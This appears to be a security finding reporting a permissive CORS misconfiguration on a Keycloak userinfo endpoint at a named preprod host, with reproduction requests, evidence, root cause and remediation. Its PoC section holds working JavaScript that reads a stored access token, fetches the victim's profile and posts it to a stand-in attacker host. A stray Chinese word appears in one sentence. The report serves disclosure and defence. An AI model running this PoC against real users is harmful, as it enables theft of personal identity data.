> HTTP excerpts are part of the report text. See linked traffic for original captured messages. Traffic evidence: 6

## Overview

The Keycloak OIDC userinfo endpoint at `identity.za.preprod.objective.cloudsmiths.ai` reflects arbitrary Origin headers in the `Access-Control-Allow-Origin` response header while also returning `Access-Control-Allow-Credentials: true`. This allows any malicious website to make credentialed cross-origin requests to the userinfo endpoint and read user profile data (email, name, roles, preferences) if the victim possesses a valid OAuth access token. Testing confirmed that the auth endpoint (`/protocol/openid-connect/auth`) does NOT return CORS headers for arbitrary origins, demonstrating that Keycloak has selective CORS protection but the userinfo endpoint was not properly restricted.

## Impact

The permissive CORS configuration on the userinfo endpoint enables cross-origin data theft when combined with token leakage vectors. An attacker who obtains a valid access token through XSS, open redirect, browser extension, Referer header exposure, or other leakage paths can exfiltrate user profile data to a malicious website. The exposed data typically includes:

- User email addresses
- Full names
- Role assignments and group memberships  
- User preferences and custom attributes

This supports the medium severity rating because exploitation requires a valid token to already be compromised through another vector; however, the impact of successful exploitation is direct access to sensitive user identity data.

## Measured impact

Three distinct arbitrary origins were tested and all received permissive CORS responses from the userinfo endpoint. The auth endpoint对照组 tested with identical origins returned zero CORS headers, confirming that 100% of tested arbitrary origins can access the userinfo endpoint cross-origin while 0% can access the protected auth endpoint.

## Affected scope

- **Component**: Keycloak Identity Provider
- **Endpoint**: `/realms/8c1a6995bd83b032fc88b714caa971ff/protocol/openid-connect/userinfo`
- **Host**: `identity.za.preprod.objective.cloudsmiths.ai`
- **Affected parties**: All users with active OAuth sessions whose tokens may be exposed through browser-based leakage vectors

## Reproduction steps

1. Send an OPTIONS preflight request to the userinfo endpoint with an arbitrary Origin header:

```http
OPTIONS /realms/8c1a6995bd83b032fc88b714caa971ff/protocol/openid-connect/userinfo HTTP/2.0
Host: identity.za.preprod.objective.cloudsmiths.ai
Origin: https://evil.example.com
Access-Control-Request-Method: GET
Access-Control-Request-Headers: Authorization
```

2. Observe the response includes:
   - `Access-Control-Allow-Origin: https://evil.example.com` (arbitrary origin reflected)
   - `Access-Control-Allow-Credentials: true` (credentials allowed)
   - `Access-Control-Allow-Methods: GET, HEAD, OPTIONS`

3. Contrast with OPTIONS to the auth endpoint using the same arbitrary origin:

```http
OPTIONS /realms/8c1a6995bd83b032fc88b714caa971ff/protocol/openid-connect/auth HTTP/2.0
Host: identity.za.preprod.objective.cloudsmiths.ai
Origin: https://attacker.example.com
Access-Control-Request-Method: GET
```

4. Observe the auth endpoint returns NO CORS headers - only standard response headers without `Access-Control-Allow-Origin`, confirming selective CORS protection exists but is not applied to the userinfo endpoint.

## Evidence

**UserInfo endpoint CORS with arbitrary origin** (traffic ID: 1797953471-6188):
- Request with `Origin: https://evil.example.com`
- Response: `Access-Control-Allow-Origin: https://evil.example.com`
- Response: `Access-Control-Allow-Credentials: true`
- Response: `Access-Control-Allow-Methods: GET, HEAD, OPTIONS`

**Multiple arbitrary origins tested** (traffic IDs: 1797952761-6120, 1797953180-6175):
- All three tested origins (`https://evil.example.com`, `https://evil.com`, `https://attacker.example.com`) received permissive CORS responses with credentials enabled

**Auth endpoint comparison** (traffic ID: 1797953183-6176):
- OPTIONS request with `Origin: https://attacker.example.com`
- Response contains only `Allow: HEAD, POST, GET, OPTIONS`
- **No CORS headers returned** - demonstrating protected endpoint behavior

## PoC

```html
<!DOCTYPE html>
<html>
<head>
    <title>CORS Token Theft PoC</title>
</head>
<body>
    <h1>Click to "Login"</h1>
    <button onclick="stealToken()">Start Attack</button>
    <pre id="result"></pre>
    
    <script>
    async function stealToken() {
        const userinfoUrl = 'https://identity.za.preprod.objective.cloudsmiths.ai/realms/8c1a6995bd83b032fc88b714caa971ff/protocol/openid-connect/userinfo';
        
        // If victim has access_token in sessionStorage or cookie
        const token = localStorage.getItem('access_token') || '[REDACTED]';
        
        try {
            const response = await fetch(userinfoUrl, {
                method: 'GET',
                credentials: 'include',  // Include cookies
                headers: {
                    'Authorization': 'Bearer ' + token
                }
            });
            
            const data = await response.json();
            document.getElementById('result').textContent = JSON.stringify(data, null, 2);
            
            // Exfiltrate to attacker server
            fetch('https://attacker.example.com/collect', {
                method: 'POST',
                body: JSON.stringify(data)
            });
        } catch (e) {
            document.getElementById('result').textContent = 'Error: ' + e.message;
        }
    }
    </script>
</body>
</html>
```

When a victim with a valid access token visits the attacker's page and triggers the JavaScript, the userinfo endpoint returns profile data that JavaScript can read due to the permissive CORS configuration.

## Root cause analysis

Keycloak's CORS configuration applies different policies to different endpoints. The auth endpoint has CORS restrictions that prevent arbitrary origin access, while the userinfo endpoint was configured (or defaulted) to reflect any provided Origin with credentials enabled. This inconsistent security policy leaves the userinfo endpoint vulnerable to cross-origin attacks.

## Remediation

**Immediate mitigation**: Configure Keycloak's CORS policy for the userinfo endpoint to only allow origins from registered, trusted client redirect URIs. Remove the wildcard/reflective CORS behavior.

**Lasting fix**: 
1. Audit all Keycloak endpoints for CORS configuration consistency
2. Implement an allowlist of permitted origins for all OIDC endpoints (token, userinfo, introspect, logout)
3. Ensure `Access-Control-Allow-Credentials: true` is only returned for explicitly allowed, registered origins
4. Consider disabling CORS entirely on sensitive endpoints where cross-origin access is not architecturally required

**Residual risk**: After remediation, verify that legitimate client applications can still access the userinfo endpoint from authorized origins. Test both browser-based JavaScript clients and server-side token validation flows.